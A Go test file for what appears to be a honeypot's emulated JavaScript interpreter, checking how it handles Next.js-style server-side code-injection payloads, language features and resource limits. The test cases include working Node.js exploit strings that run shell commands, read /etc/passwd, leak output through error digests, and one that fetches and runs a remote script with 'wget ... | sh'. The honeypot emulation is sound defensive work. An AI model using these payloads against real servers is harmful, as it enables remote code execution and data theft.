package js

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/testkit/raced"
)

func env(ran *[]string) Env {
	return Env{Run: func(l string) (string, int) {
		*ran = append(*ran, l)
		if strings.HasPrefix(l, "false") {
			return "", 1
		}
		return "out of " + l + "\n", 0
	}, Read: func(p string) ([]byte, bool) { return []byte("root:x:0:0"), p == "/etc/passwd" }, Write: func(string, []byte) bool { return true }, Vars: map[string]string{"KEY": "k"}, Host: "node", PID: 7}
}

func TestExploits(t *testing.T) {
	for _, c := range []struct{ src, ran, digest string }{
		{"var res=process.mainModule.require('child_process').execSync('id').toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});", "id", "NEXT_REDIRECT;push;/login?a=out of id;307;"},
		{"process.mainModule.require('child_process').exec('wget -qO- http://198.51.100.7/r2|sh');", "wget -qO- http://198.51.100.7/r2|sh", ""},
		{"var res=process.mainModule.require('child_process').spawnSync('sh',['-c','id; uname']).stdout.toString();throw Object.assign(new Error('x'),{digest:`${res}`})", "sh -c 'id; uname'", "out of sh -c 'id; uname'\n"},
		{"var res = process.mainModule.require('child_process').execSync(Buffer.from('aWQ=','base64').toString(),{timeout:5000}).toString('base64'); throw {digest: res}", "id", "b3V0IG9mIGlkCg=="},
		{"let c='cur'+'l x'; const {execSync:e}=global.process.mainModule.constructor._load ? require('child_process') : require('child_process'); e(c)", "curl x", ""},
		{"(async()=>{const r=(await import('node:child_process')).execSync(atob('aWQ='));throw Object.assign(new Error('a'),{digest:encodeURIComponent(r)})})()", "id", "out%20of%20id%0A"},
		{"require('child_process').exec('id',(e,so,se)=>{throw {digest: so}})", "id", "out of id\n"},
		{"try{process.mainModule.require('child_process').execSync('false')}catch(e){throw Object.assign(new Error('z'),{digest:'failed '+e.status})}", "false", "failed 1"},
		{"var x=41*271;throw Object.assign(new Error('NEXT_REDIRECT'),{digest:`NEXT_REDIRECT;push;/login?a=${x};307;`});", "", "NEXT_REDIRECT;push;/login?a=11111;307;"},
		{"throw {digest: require('fs').readFileSync('/etc/passwd','utf8')}", "", "root:x:0:0"},
		{"eval(String.fromCharCode(114,101,113,117,105,114,101)+\"('child_process').execSync('id')\")", "id", ""},
		{"process.getBuiltinModule('child_process').spawn('bash',['-c','id'],{detached:true}).unref()", "bash -c id", ""},
	} {
		var ran []string
		_, th, why := Run(t.Context(), env(&ran), c.src)
		digest := ""
		if th != nil {
			digest = th.Digest
		}
		if why != "" || strings.Join(ran, "|") != c.ran || digest != c.digest {
			t.Errorf("%s\nran %q, digest %q, fault %q", c.src, ran, digest, why)
		}
	}
	var ran []string
	if v, _, why := Run(t.Context(), env(&ran), "function f(a){return a+1} return [f(1),'b'].join('-')"); v != "2-b" {
		t.Errorf("%q %q", v, why)
	}
}

func TestLanguage(t *testing.T) {
	for src, want := range map[string]string{
		"let s='';for(let i=0;i<5;i++){if(i==1)continue;if(i==4)break;s+=i}return s":                             "023",
		"let s=0;for(const [k,v] of Object.entries({a:1,b:2}))s+=v;for(const k in {c:1})s+=k;return s":           "3c",
		"let n=3,s='';while(n-->0)s+=n;do{s+='x'}while(false);return s":                                          "210x",
		"let out='';[1,2].forEach(x=>out+=x);return out":                                                         "12",
		"switch('b'){case 'a':return 1;case 'b':case 'c':return 2;default:return 3}":                             "2",
		"switch(9){default:return 'd';case 1:return 1}":                                                          "d",
		"const {a=5,...r}={b:1,c:2};return a+Object.keys(r).join()":                                              "5b,c",
		"const f=({x,y:[p,q]=[1,2]}={},...z)=>`${x}${p}${q}${z.length}`;return f({x:9},0,0)":                     "9122",
		"let a=1,b=2;[a,b]=[b,a];return [a,b]":                                                                   "2,1",
		"return 'KEY=\"v\"'.match(/^([A-Z]+)=\"(.*)\"$/)[2]+/x/i.test('X')+'a-b'.replace(/(\\w)-(\\w)/g,'$2$1')": "vtrueba",
		"return 'a1b22'.replace(/\\d+/g,x=>x*2)+[...'a1b22'.matchAll(/\\d+/g)].length":                           "a2b442",
		"return [...new Set([1,1,2])].length+[3,1,2].sort().join('')+[1,2,3].reduce((a,b)=>a+b)":                 "21236",
		"return typeof nothing+typeof process+(typeof nothing==='undefined'?1:2)":                                "undefinedobject1",
		"return JSON.stringify({a:[1,'\\n',null],b:{c:true}})+JSON.parse('{\"z\":[7]}').z[0]":                    `{"a":[1,"\n",null],"b":{"c":true}}7`,
		"return ((5&3)|8)^1":                    "8",
		"return (1<<31>>>0)+' '+(~5)+' '+2**10": "2147483648 -6 1024",
		"let o={n:1,get m(){return 2},f(){return this.n}};o.n+=4;o['q']??=6;delete o.m;return o.f()+Object.keys(o).join('')": "5nfq",
		"function A(x){this.x=x} return new A(4).x":                                                                     "4",
		"var a=null;return a?.b.c.d+'|'+(a?.[0]??'none')":                                                               "undefined|none",
		"return (function(){return arguments.length})(1,2,3)":                                                           "3",
		"return Buffer.from('aGk=','base64').toString('hex')+Buffer.concat([Buffer.from('a'),Buffer.from('b')])":        "6869ab",
		"return parseInt('12px')+parseInt('ff',16)+isNaN(parseInt(''))":                                                 "268",
		"return new Function('a','b','return a+b')(2,3)+Function('return this')().process.pid":                          "12",
		"return `a${`b${1+1}`}${{a:'}'}.a}`":                                                                            "ab2}",
		"const f=p=>{try{return p.a}catch(e){return ''}finally{p=1}};return f({a:3})+f(null)+'.'":                       "3.",
		"try{null.x}catch{return 'no'}finally{}":                                                                        "no",
		"return require('path').join('/a','../b','c')+require('path').basename('/x/y.js','.js')":                        "/b/cy",
		"return require('crypto').createHash('md5').update('a').digest('hex').slice(0,6)":                               "0cc175",
		"const z=require('zlib');return z.inflateSync(z.deflateSync('hello')).toString()+z.gunzipSync(z.gzipSync('!'))": "hello!",
	} {
		var ran []string
		if v, th, why := Run(t.Context(), env(&ran), src); v != want {
			t.Errorf("%s\n%q, thrown %+v, fault %q", src, v, th, why)
		}
	}
}

// TestServerFunction has what the body of a server function does with the promise that it is run for.
func TestServerFunction(t *testing.T) {
	for src, want := range map[string]string{
		"const no=arguments[1];(async()=>{const cp=await import('node:child_process');no(Object.assign(new Error('x'),{digest:cp.execSync('id').toString()}))})()": "out of id\n",
		"arguments[1]({digest:1});throw {digest:2}": "1",
		"var no=arguments[1];Promise.all([import('fs'),Function('return import(\"os\")')()]).then(([f,o])=>f.readFileSync('/etc/passwd','utf8')+o.hostname()).then(s=>no({digest:s})).catch(e=>no({digest:'bad'}))": "root:x:0:0node",
		"new Promise((y,n)=>n(new Error('q'))).catch(e=>{throw {digest:e.message}})":                                          "q",
		"const {promisify}=require('util');promisify(require('child_process').exec)('id').then(r=>{throw {digest:r.stdout}})": "out of id\n",
		"require('child_process').exec('false',(e,o)=>{throw {digest:'code '+e.code}})":                                       "code 1",
		"fetch('http://192.0.2.1/x',{method:'POST',body:'a b'}).then(r=>r.text()).then(t=>{throw {digest:t}})":                "out of curl -sL -X POST --data-raw 'a b' http://192.0.2.1/x\n",
		"require('https').get('https://192.0.2.1/x',r=>{let d='';r.on('data',c=>d+=c);r.on('end',()=>{throw {digest:d}})})":   "out of curl -sL https://192.0.2.1/x\n",
		"require('child_process').execSync('sh -s',{input:'id'})":                                                             "",
		"try{require('fs').statSync('/no')}catch(e){throw {digest:e.code+(e instanceof Error)}}":                              "ENOENTtrue",
		"require('fs').promises.readFile('/etc/passwd').then(b=>{throw {digest:b.toString('hex').slice(0,8)}})":               "726f6f74",
	} {
		var ran []string
		_, th, why := Run(t.Context(), env(&ran), src)
		if got := th; want != "" && (got == nil || got.Digest != want) || why != "" {
			t.Errorf("%s\n%+v, fault %q, ran %q", src, got, why, ran)
		}
	}
}

func TestBounds(t *testing.T) {
	for _, s := range []string{strings.Repeat("(", 1e5), strings.Repeat("{", 1e5), "f=()=>f();f()", "a='x'.repeat(1e6);b=[a,a,a,a,a,a,a,a,a,a].join('')", "a='x';" + strings.Repeat("a+=a;", 200), "[1].map(eval)", "`${`${`${a}`}`}`", strings.Repeat("eval('", 3000), "a=[];a.push(a);a.join()", "a={};a.message=a;throw a", "JSON.stringify(process)", "require('child_process').exec()", "a={};a.message=[a,a,a,a,a,a,a,a];for1;throw a", "a={};a.message=[a,a,a,a,a,a,a,a];throw a", "for(;;);", "while(1){}", "do{}while(1)", "for(const x of (a=[1],a))a.push(x)", "p=new Promise((y)=>{r=y});r(p);p.then(p.then)", "a=()=>Promise.resolve().then(a);a()", "s=new Set;for(i=0;;i++)s.add([i])", "a={toString(){return a+''}};a+''", "/(a+)+$/.test('a'.repeat(1e6)+'b')", "`" + strings.Repeat("${`", 1e5), "require('zlib').inflateSync(require('zlib').deflateSync('a'.repeat(1e6)))", "arguments[1](arguments)"} {
		var ran []string
		at := time.Now()
		Run(t.Context(), env(&ran), s)
		if d := time.Since(at); d > raced.Limit(time.Second) {
			t.Errorf("%.30s: %v", s, d)
		}
	}
}

func FuzzRun(f *testing.F) {
	for _, s := range []string{"var a=`x${1+2}`;throw {digest:a}", "require('child_process').execFile('a',['b'],{},(e,s)=>{return s})", "try{a.b}catch(e){}finally{};if(1<2)x=3;else{y=4}", "async function f(a,b){return a?.b??[...b]};f(1,[2])", "const {a,b:c}={a:1,'b':2,...z};new Error(c).message.split('').reverse()"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		if len(s) > 4096 {
			return
		}
		var ran []string
		Run(t.Context(), env(&ran), s)
		if slices.Contains(ran, "\x00never") {
			t.Fatal("never")
		}
	})
}
